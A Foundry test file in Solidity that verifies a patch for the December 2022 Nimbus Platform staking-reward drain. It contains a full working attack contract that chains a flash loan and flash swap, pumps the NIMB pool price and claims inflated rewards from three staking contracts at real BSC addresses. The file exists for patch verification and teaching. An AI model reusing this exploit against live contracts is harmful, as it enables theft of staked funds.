// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Nimbus Platform (Dec 2022) staking-reward drain.
//
// The fix (patch/fix.diff): earnedByNonce() accrues the reward on the staked amount
// (stakingTokenAmount) and converts stakingToken -> rewardsPaymentToken, instead of
// accruing on the NIMB-denominated rewardsTokenAmount and converting
// rewardsToken (NIMB) -> rewardsPaymentToken (GNIMB) at the claim-time AMM spot price.
// In all three contracts stakingToken == rewardsPaymentToken == GNIMB, so the
// conversion is the identity and no price is read when a reward is paid.
//
// The patched runtimes in patch/runtime/<address>.hex are the patched sources
// (patch/src/...) compiled with each on-chain contract's exact compiler settings,
// immutables carried over; they are built by crypto-training's
// scripts/build-poc-patch.mjs and are the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-Nmbplatform_exp --match-path test/Nmbplatform_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface INBU_WBNB is IERC20Like {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
}

interface IWBNBLike is IERC20Like {
    function withdraw(uint256 wad) external;
}

interface IStakingFixedAPY {
    function stake(uint256 amount) external;
    function getReward() external;
    function withdraw(uint256 nonce) external;
    function earned(address account) external view returns (uint256);
    function stakingToken() external view returns (address);
    function rewardsToken() external view returns (address);
    function rewardsPaymentToken() external view returns (address);
    function rewardRate() external view returns (uint256);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IDVMLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant GNIMB = IERC20Like(0x99C486b908434Ae4adF567e9990A929854d0c955);
IERC20Like constant NIMB = IERC20Like(0xCb492C701F7fe71bC9C4B703b84B0Da933fF26bB);
INBU_WBNB constant NBU_WBNB = INBU_WBNB(0xA2CA18FC541B7B101c64E64bBc2834B05066248b);
IRouterLike constant ROUTER = IRouterLike(0x2C6cF65f3cD32a9Be1822855AbF2321F6F8f6b24);
IPairLike constant PAIR = IPairLike(0xaCAac9311b0096E04Dfe96b6D87dec867d3883Dc); // WBNB pair (flash-swap source)
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
IStakingFixedAPY constant STAKING_1 = IStakingFixedAPY(0x3aA2B9de4ce397d93E11699C3f07B769b210bBD5);
IStakingFixedAPY constant STAKING_2 = IStakingFixedAPY(0x706065716569f20971F9CF8c66D092824c284584);
IStakingFixedAPY constant STAKING_3 = IStakingFixedAPY(0xdEF57A7722D4411726ff40700Eb7b6876BEE7ECB);

function _swap(address from, address to, uint256 amount, address recipient) {
    address[] memory path = new address[](2);
    path[0] = from;
    path[1] = to;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, recipient, block.timestamp);
}

/// The DeFiHackLabs attack from test/Nmbplatform_exp.sol in one contract (as in the
/// Playground's synthetic exploit): this contract is the staker in all three staking
/// contracts, and run() is the flash-loan price manipulation + claims + unwind + repay.
contract NimbAttacker {
    uint256 flashLoanAmount;
    uint256 flashSwapAmount;

    /// Setup, as in the PoC: 20 BNB -> NBU_WBNB, split 16 / 2 / 2, each part swapped
    /// to GNIMB and staked in one of the three contracts.
    function stakeAll() external payable {
        NBU_WBNB.deposit{value: msg.value}();
        NBU_WBNB.approve(address(ROUTER), type(uint256).max);
        _stakeWith(STAKING_1, 16 ether);
        _stakeWith(STAKING_2, 2 ether);
        _stakeWith(STAKING_3, 2 ether);
    }

    function _stakeWith(IStakingFixedAPY staking, uint256 nbu) internal {
        uint256 before = GNIMB.balanceOf(address(this));
        _swap(address(NBU_WBNB), address(GNIMB), nbu, address(this));
        uint256 got = GNIMB.balanceOf(address(this)) - before;
        GNIMB.approve(address(staking), type(uint256).max);
        staking.stake(got);
    }

    function run() external {
        flashLoanAmount = WBNB.balanceOf(DODO);
        IDVMLike(DODO).flashLoan(flashLoanAmount, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        flashSwapAmount = WBNB.balanceOf(address(PAIR)) - 1e18;
        PAIR.swap(flashSwapAmount, 0, address(this), new bytes(1));
        WBNB.transfer(DODO, flashLoanAmount);
    }

    function BiswapCall(address, uint256, uint256, bytes calldata) external {
        WBNB.withdraw(WBNB.balanceOf(address(this)));
        NBU_WBNB.deposit{value: address(this).balance}();
        // Reward price manipulation: dump ~59,000 NBU_WBNB into the thin NIMB pool.
        _swap(address(NBU_WBNB), address(NIMB), NBU_WBNB.balanceOf(address(this)), address(this));
        STAKING_1.getReward();
        STAKING_2.getReward();
        STAKING_3.getReward();
        // Unwind: sell the NIMB back, dump the GNIMB, repay the flash swap.
        NIMB.approve(address(ROUTER), type(uint256).max);
        _swap(address(NIMB), address(NBU_WBNB), NIMB.balanceOf(address(this)), address(this));
        GNIMB.approve(address(ROUTER), type(uint256).max);
        _swap(address(GNIMB), address(NBU_WBNB), GNIMB.balanceOf(address(this)), address(this));
        NBU_WBNB.withdraw(NBU_WBNB.balanceOf(address(this)));
        address(WBNB).call{value: address(this).balance}("");
        WBNB.transfer(address(PAIR), flashSwapAmount * 1000 / 998 + 1000);
    }

    receive() external payable {}
}

contract NmbplatformPatchTest is Test {
    uint256 constant FORK_BLOCK = 23_639_507;
    string constant RT_1 = "patch/runtime/0x3aa2b9de4ce397d93e11699c3f07b769b210bbd5.hex";
    string constant RT_2 = "patch/runtime/0x706065716569f20971f9cf8c66d092824c284584.hex";
    string constant RT_3 = "patch/runtime/0xdef57a7722d4411726ff40700eb7b6876bee7ecb.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(address(STAKING_1), "StakingRewardFixedAPY");
        vm.label(address(STAKING_2), "LockStakingRewardFixedAPY#2");
        vm.label(address(STAKING_3), "LockStakingRewardFixedAPY#3");
    }

    function _etch(address target, string memory file) internal {
        vm.etch(target, vm.parseBytes(vm.trim(vm.readFile(file))));
    }

    function _applyPatch() internal {
        _etch(address(STAKING_1), RT_1);
        _etch(address(STAKING_2), RT_2);
        _etch(address(STAKING_3), RT_3);
    }

    /// The PoC tops the staking contracts up with GNIMB so the inflated payout can be
    /// paid in full (test: deal 13,855,114 GNIMB to staking #1, transfers to #2/#3).
    /// Here the same top-ups are added on top of what each contract already holds.
    function _topUp() internal {
        deal(address(GNIMB), address(STAKING_1), GNIMB.balanceOf(address(STAKING_1)) + 13_855_114 ether);
        deal(address(GNIMB), address(STAKING_2), GNIMB.balanceOf(address(STAKING_2)) + 1_500_000 ether);
        deal(address(GNIMB), address(STAKING_3), GNIMB.balanceOf(address(STAKING_3)) + 1_500_000 ether);
    }

    function _prepareAttack() internal returns (NimbAttacker attacker) {
        attacker = new NimbAttacker{salt: keccak256("nmb-patch")}(); // CREATE2: the fork state already has code at the CREATE address
        vm.deal(address(this), 20 ether);
        attacker.stakeAll{value: 20 ether}();
        vm.warp(block.timestamp + 8 days);
        _topUp();
    }

    function _stakingBalances() internal view returns (uint256 b1, uint256 b2, uint256 b3) {
        b1 = GNIMB.balanceOf(address(STAKING_1));
        b2 = GNIMB.balanceOf(address(STAKING_2));
        b3 = GNIMB.balanceOf(address(STAKING_3));
    }

    /// Control: on the original code the same attack drains the staking contracts.
    function test_vulnerable_exploitDrainsStakingRewards() public {
        NimbAttacker attacker = _prepareAttack();
        (uint256 b1, uint256 b2, uint256 b3) = _stakingBalances();
        attacker.run();
        (uint256 a1, uint256 a2, uint256 a3) = _stakingBalances();
        uint256 drained = (b1 - a1) + (b2 - a2) + (b3 - a3);
        emit log_named_decimal_uint("vulnerable: GNIMB paid out by the 3 staking contracts", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        assertGt(drained, 10_000_000 ether, "vulnerable staking should pay out > 10M GNIMB");
        assertGt(WBNB.balanceOf(address(attacker)), 300 ether, "vulnerable attack should net > 300 WBNB");
    }

    /// The patched contracts: the same attack (same stakes, same 8 days, same top-ups,
    /// same flash loans and pump) earns only the honest reward, cannot repay the flash
    /// swap and reverts; the staking contracts keep all their GNIMB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        NimbAttacker attacker = _prepareAttack();
        uint256 owed = STAKING_1.earned(address(attacker)) + STAKING_2.earned(address(attacker))
            + STAKING_3.earned(address(attacker));
        emit log_named_decimal_uint("patched: honest reward owed to the attacker (GNIMB)", owed, 18);
        (uint256 b1, uint256 b2, uint256 b3) = _stakingBalances();

        vm.expectRevert();
        attacker.run();

        (uint256 a1, uint256 a2, uint256 a3) = _stakingBalances();
        assertEq(a1, b1, "staking #1 keeps its GNIMB");
        assertEq(a2, b2, "staking #2 keeps its GNIMB");
        assertEq(a3, b3, "staking #3 keeps its GNIMB");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "no WBNB profit");
        assertLt(owed, 1_000 ether, "only the honest 8-day reward is owed");
    }

    /// Even with the flash-swap repayment out of the picture, the pump no longer moves
    /// the payout: a whale's 59,000 NBU_WBNB dump into the NIMB pool leaves earned()
    /// unchanged (it moves it ~50,000x on the original code).
    function test_patched_rewardIgnoresNimbSpotPrice() public {
        _applyPatch();
        NimbAttacker staker = _prepareAttack();
        uint256 e1 = STAKING_1.earned(address(staker));
        uint256 e2 = STAKING_2.earned(address(staker));
        uint256 e3 = STAKING_3.earned(address(staker));

        address whale = makeAddr("whale");
        vm.deal(whale, 59_000 ether);
        vm.startPrank(whale);
        NBU_WBNB.deposit{value: 59_000 ether}();
        NBU_WBNB.approve(address(ROUTER), type(uint256).max);
        _swap(address(NBU_WBNB), address(NIMB), 59_000 ether, whale);
        vm.stopPrank();
        assertGt(NIMB.balanceOf(whale), 60_000_000 ether, "NIMB pool was emptied");

        assertEq(STAKING_1.earned(address(staker)), e1, "staking #1 reward unchanged by the pump");
        assertEq(STAKING_2.earned(address(staker)), e2, "staking #2 reward unchanged by the pump");
        assertEq(STAKING_3.earned(address(staker)), e3, "staking #3 reward unchanged by the pump");
    }

    /// The patched staking still serves honest users: the fixed APY is paid in GNIMB on
    /// the staked GNIMB, and the principal can be withdrawn.
    function test_patched_honestStakerEarnsFixedApy() public {
        _applyPatch();
        assertEq(STAKING_1.stakingToken(), address(GNIMB));
        assertEq(STAKING_1.rewardsPaymentToken(), address(GNIMB));
        assertEq(STAKING_2.stakingToken(), address(GNIMB));
        assertEq(STAKING_2.rewardsPaymentToken(), address(GNIMB));
        assertEq(STAKING_3.stakingToken(), address(GNIMB));
        assertEq(STAKING_3.rewardsPaymentToken(), address(GNIMB));

        address alice = makeAddr("alice");
        uint256 amount = 100_000 ether;
        deal(address(GNIMB), alice, 2 * amount);
        uint256 rate1 = STAKING_1.rewardRate();
        uint256 rate2 = STAKING_2.rewardRate();

        vm.startPrank(alice);
        GNIMB.approve(address(STAKING_1), type(uint256).max);
        GNIMB.approve(address(STAKING_2), type(uint256).max);
        STAKING_1.stake(amount);
        STAKING_2.stake(amount);
        vm.stopPrank();

        vm.warp(block.timestamp + 30 days);
        uint256 want1 = amount * 30 days * rate1 / (100 * 365 days);
        uint256 want2 = amount * 30 days * rate2 / (100 * 365 days);
        assertEq(STAKING_1.earned(alice), want1, "staking #1: rate% a year on the staked GNIMB");
        assertEq(STAKING_2.earned(alice), want2, "staking #2: rate% a year on the staked GNIMB");

        vm.startPrank(alice);
        STAKING_1.getReward();
        STAKING_2.getReward();
        assertEq(GNIMB.balanceOf(alice), want1 + want2, "rewards paid in GNIMB");
        STAKING_1.withdraw(0);
        vm.stopPrank();
        assertEq(GNIMB.balanceOf(alice), want1 + want2 + amount, "principal withdrawn from staking #1");
        assertEq(STAKING_1.earned(alice), 0, "a withdrawn stake earns nothing");
        emit log_named_decimal_uint("patched: alice's 30-day reward from staking #1 (GNIMB)", want1, 18);
        emit log_named_decimal_uint("patched: alice's 30-day reward from staking #2 (GNIMB)", want2, 18);
    }
}
